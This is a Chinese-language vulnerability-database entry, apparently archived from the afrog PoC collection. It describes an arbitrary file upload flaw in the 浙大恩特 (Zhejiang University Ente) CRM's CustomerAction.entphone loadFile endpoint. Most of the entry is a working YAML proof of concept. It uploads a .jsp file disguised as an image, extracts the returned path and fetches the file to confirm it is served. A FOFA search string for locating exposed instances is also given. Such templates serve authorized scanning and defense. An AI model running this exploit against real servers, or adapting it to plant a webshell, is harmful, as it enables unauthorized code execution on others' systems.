---
title: 'entsoft-crm-customeraction-entphone-fileupload: 浙大恩特CRM/entsoft/CustomerAction.entphone;.js?method=loadFile任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 浙大恩特
product: entsoft-crm-customeraction-entphone-fileupload
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/entsoft-crm-customeraction-entphone-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/pII1UKPBn36UTJP1xSo7NjDmjg1BCtAAxTtX3aYh-HE_Oj2U2bhFg9NyLFNxW4QhsXYhMipGaZqGRj8FSpxWLKStkSPjq3Zo2pJgMLWk4lkkX56avcE7FAPU7tIGJ3fKGO_hBZVj2GY0VXiVZuAzXwcQKwhtILOv98YZa4Vhcdxk1uJpcXdMzlDdww
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E5%92%8Csql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://developer.aliyun.com/article/1376004
- https://blog.csdn.net/zkaqlaoniao/article/details/134831017
- https://stack.chaitin.com/techblog/detail/178
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fcrmbasicaction%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://cn-sec.com/archives/2207177.html
- https://github.com/luck-ying/Library-POC/blob/master/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0_entphone.py
- https://zhuanlan.zhihu.com/p/1961836312861577773
---

# entsoft-crm-customeraction-entphone-fileupload: 浙大恩特CRM/entsoft/CustomerAction.entphone;.js?method=loadFile任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pII1UKPBn36UTJP1xSo7NjDmjg1BCtAAxTtX3aYh-HE_Oj2U2bhFg9NyLFNxW4QhsXYhMipGaZqGRj8FSpxWLKStkSPjq3Zo2pJgMLWk4lkkX56avcE7FAPU7tIGJ3fKGO_hBZVj2GY0VXiVZuAzXwcQKwhtILOv98YZa4Vhcdxk1uJpcXdMzlDdww) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：entsoft-crm-customeraction-entphone-fileupload
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

浙大恩特CRM/entsoft/CustomerAction.entphone;.js?method=loadFile任意文件上传fofa: title="欢迎使用浙大恩特客户资源管理系统"

## PoC

```yaml
id: entsoft-crm-customeraction-entphone-fileupload

info:
  name: 浙大恩特CRM/entsoft/CustomerAction.entphone;.js?method=loadFile任意文件上传
  author: wuha
  severity: critical
  verified: true
  description: |-
    浙大恩特CRM/entsoft/CustomerAction.entphone;.js?method=loadFile任意文件上传
    fofa: title="欢迎使用浙大恩特客户资源管理系统"
  reference:
    - https://mp.weixin.qq.com/s/yesxZD71HEKxpxQrmnsBrg
  tags: entsoft,fileupload
  created: 2023/11/14

set:
  randstr: randomLowercase(12)
  randbody: randomLowercase(30)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /entsoft/CustomerAction.entphone;.js?method=loadFile
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"{{randstr}}.jsp\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'"filepath"')
    output:
      search: '"\"filepath\":\"/(?P<filename>.+?)\"}".bsubmatch(response.body)'
      filename: search["filename"]
  r1:
    request:
      method: GET
      path: /{{filename}}
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_entsoft-crm-customeraction-entphone-fileupload-浙大恩特crm-entsoft-customeraction-entphone-js.yaml`](../../pocs/2025/2025_entsoft-crm-customeraction-entphone-fileupload-浙大恩特crm-entsoft-customeraction-entphone-js.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/entsoft-crm-customeraction-entphone-fileupload.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E5%92%8Csql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://developer.aliyun.com/article/1376004
- https://blog.csdn.net/zkaqlaoniao/article/details/134831017
- https://stack.chaitin.com/techblog/detail/178
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fcrmbasicaction%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://cn-sec.com/archives/2207177.html
- https://github.com/luck-ying/Library-POC/blob/master/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0_entphone.py
- https://zhuanlan.zhihu.com/p/1961836312861577773
